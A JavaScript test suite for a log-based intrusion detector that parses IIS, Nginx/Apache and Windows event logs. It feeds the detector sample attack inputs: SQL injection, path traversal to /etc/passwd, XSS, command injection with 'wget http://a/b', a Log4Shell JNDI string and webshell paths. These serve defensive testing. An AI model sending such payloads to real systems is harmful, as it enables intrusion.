import assert from 'node:assert/strict';
import test from 'node:test';
import { actorOf, inRanges, isBlockable, parseIp, parseRange } from '../src/ip.js';
import { parseCombined, parseIis } from '../src/parsers.js';
import { Detector } from '../src/detector.js';

const T = Date.parse('2026-01-10T12:00:00Z');
const http = (o = {}) => ({ kind: 'http', time: T, ip: '203.0.113.5', viaProxy: false, method: 'GET', path: '/', query: '', status: 200, win32: 0, ua: 'Mozilla/5.0', host: 'x', ...o });
const win = (eventId, data = {}, o = {}) => ({ kind: 'windows', time: T, eventId, provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', data, ip: data.IpAddress, ...o });
const rules = (d, e) => d.process(e).map((f) => f.rule);

test('endereços: normalização, faixas e limites de bloqueio', () => {
  assert.equal(parseIp('::ffff:203.0.113.5').text, '203.0.113.5');
  for (const bad of ['-', '', '1.2.3', '999.1.1.1', undefined, 'LOCAL']) assert.equal(parseIp(bad), null);
  assert.equal(actorOf('2001:db8:1:2:aaaa::9'), '2001:db8:1:2::/64');
  assert.equal(actorOf('2001:db8:1:2:bbbb::1'), actorOf('2001:db8:1:2:aaaa::9'));
  const r = [parseRange('10.0.0.0/8'), parseRange('2001:db8:1:2::50')];
  assert.ok(inRanges('10.255.0.1', r));
  assert.ok(!inRanges('11.0.0.1', r));
  assert.ok(inRanges('2001:db8:1:2::/64', r)); // bloquear o /64 atingiria um IP protegido
  assert.ok(isBlockable('203.0.113.0/24'));
  for (const wide of ['0.0.0.0', '0.0.0.0/0', '203.0.0.0/16', '::/0', '1.2.3.4/x', '1.2.3.4/24/1']) assert.ok(!isBlockable(wide), wide);
});

test('lê logs do IIS e do Nginx/Apache', () => {
  const fields = 'date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken'.split(' ');
  const e = parseIis('2026-01-10 12:00:00 10.0.0.1 GET /a+b id=1 443 - 203.0.113.5 Mozilla/5.0+(X) - 200 0 0 15', fields);
  assert.deepEqual([e.time, e.ip, e.path, e.query, e.status, e.ua], [T, '203.0.113.5', '/a b', 'id=1', 200, 'Mozilla/5.0 (X)']);
  assert.equal(parseIis('linha quebrada', fields), null);
  const c = parseCombined('203.0.113.5 - - [10/Jan/2026:09:00:00 -0300] "POST /login?x=1 HTTP/1.1" 401 12 "-" "curl/8"');
  assert.deepEqual([c.time, c.method, c.path, c.query, c.status, c.ua], [T, 'POST', '/login', 'x=1', 401, 'curl/8']);
  assert.equal(parseCombined('lixo'), null);
});

test('proxy confiável: usa o cliente real e ignora X-Forwarded-For forjado', () => {
  const proxies = [parseRange('198.51.100.0/24')];
  const line = (peer, xff) => parseCombined(`${peer} - - [10/Jan/2026:12:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x" "${xff}"`, proxies);
  assert.deepEqual([line('198.51.100.7', '8.8.8.8, 203.0.113.9').ip, line('198.51.100.7', '1.1.1.1').viaProxy], ['203.0.113.9', true]);
  assert.deepEqual([line('203.0.113.5', '8.8.8.8').ip, line('203.0.113.5', '8.8.8.8').viaProxy], ['203.0.113.5', false]);
  const f = new Detector().process(http({ ua: 'sqlmap/1.8', viaProxy: true }));
  assert.equal(f[0].block, false);
});

test('reconhece ataques web, inclusive codificados', () => {
  const cases = [
    ['web.sqli', { query: "id=1%27%20OR%20%271%27=%271" }], ['web.sqli', { query: 'id=1+UNION/**/ALL+SELECT+1' }],
    ['web.traversal', { query: 'f=%252e%252e%252f%252e%252e%252fetc/passwd' }], ['web.traversal', { path: '/..\\..\\windows\\win.ini' }],
    ['web.xss', { query: 'q=%3Cscript%3Ealert(1)' }], ['web.rce', { query: 'h=1;wget http://a/b' }], ['web.rce', { query: 'c=cmd.exe%20/c%20dir' }],
    ['web.log4shell', { ua: '${jndi:ldap://a}' }], ['web.scanner', { ua: 'sqlmap/1.8' }],
    ['web.sensitive', { path: '/.env', status: 404 }], ['web.sensitive.exposed', { path: '/web.config.bak' }], ['web.webshell', { path: '/up/cmd.aspx', status: 404 }],
  ];
  for (const [rule, e] of cases) assert.ok(rules(new Detector(), http(e)).includes(rule), `${rule} ${JSON.stringify(e)}`);
});

test('não acusa tráfego comum', () => {
  const d = new Detector();
  const ok = [
    { path: '/webhook.php' }, { path: '/website.json' }, { path: '/environment' }, { path: '/.well-known/acme-challenge/x' },
    { query: "q=D'Agua+or+copo&p=2" }, { query: 'q=select+a+plan+from+union+bank' }, { query: 'next=/conta;tab=2' }, { query: 'q=curso de powershell e cat food' },
    { query: 'price=$10&note=a|b' }, { path: '/shell-station' }, { query: 'data=onload=1' }, { query: 'url=../img/a.png' },
  ];
  for (const e of ok) assert.deepEqual(rules(d, http(e)), [], JSON.stringify(e));
});

test('pontuação: SQLi isolado não bloqueia, repetição sim, fora da janela não', () => {
  const sqli = { query: 'id=1 union select 1' };
  const d = new Detector();
  assert.equal(d.process(http(sqli))[0].block, false);
  assert.equal(d.process(http({ ...sqli, time: T + 1000 }))[0].block, true);
  const slow = new Detector();
  slow.process(http(sqli));
  assert.equal(slow.process(http({ ...sqli, time: T + 11 * 60_000 }))[0].block, false);
});

test('limites por volume e início normal da autenticação do Windows', () => {
  const d = new Detector({ loginPaths: ['/Login'] });
  const run = (n, e) => { let last; for (let i = 0; i < n; i += 1) last = rules(d, http({ time: T + i * 100, ...e })); return last; };
  assert.deepEqual(run(39, { status: 404 }), []);
  assert.deepEqual(run(1, { status: 404 }), ['web.scan']);
  assert.deepEqual(run(20, { method: 'POST', path: '/login', ip: '203.0.113.6' }), ['web.login-bruteforce']);
  assert.deepEqual(run(30, { status: 401, ip: '203.0.113.7', win32: 1326 }), ['web.auth-failures']);
  assert.deepEqual(run(200, { status: 401, ip: '203.0.113.8', win32: 2148074254 }), []);
});

test('eventos do Windows', () => {
  const d = new Detector();
  const fail = win(4625, { IpAddress: '203.0.113.5', TargetUserName: 'admin' });
  for (let i = 0; i < 9; i += 1) assert.deepEqual(rules(d, fail), []);
  assert.equal(d.process(fail)[0].block, true);
  assert.deepEqual(rules(d, win(4624, { IpAddress: '203.0.113.5', TargetUserName: 'admin' })), ['win.logon-after-failures']);
  assert.deepEqual(rules(d, win(4624, { IpAddress: '203.0.113.99', TargetUserName: 'ana' })), []);
  // Nome do grupo em português: vale o SID.
  assert.deepEqual(rules(d, win(4732, { TargetUserName: 'Administradores', TargetSid: 'S-1-5-32-544' })), ['win.admin-added']);
  assert.deepEqual(rules(d, win(4732, { TargetUserName: 'Usuários', TargetSid: 'S-1-5-32-545' })), []);
  const spawn = (child) => win(4688, { ParentProcessName: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', NewProcessName: child });
  assert.deepEqual(rules(d, spawn('C:\\Windows\\System32\\cmd.exe')), ['win.web-shell-exec']);
  assert.deepEqual(rules(d, spawn('C:\\Windows\\Microsoft.NET\\csc.exe')), []);
  assert.deepEqual(rules(d, win(1102, {}, { provider: 'Microsoft-Windows-Eventlog' })), ['win.log-cleared']);
  assert.deepEqual(rules(d, win(1102, {}, { provider: 'Outro' })), []);
});

test('memória limitada sob muitas origens', () => {
  const d = new Detector({ maxKeys: 100 });
  for (let i = 0; i < 1000; i += 1) d.process(http({ ip: `203.0.${i >> 8}.${i & 255}` }));
  assert.ok(d.windows.size <= 100);
  d.prune(T + 3_600_000);
  assert.equal(d.windows.size, 0);
});
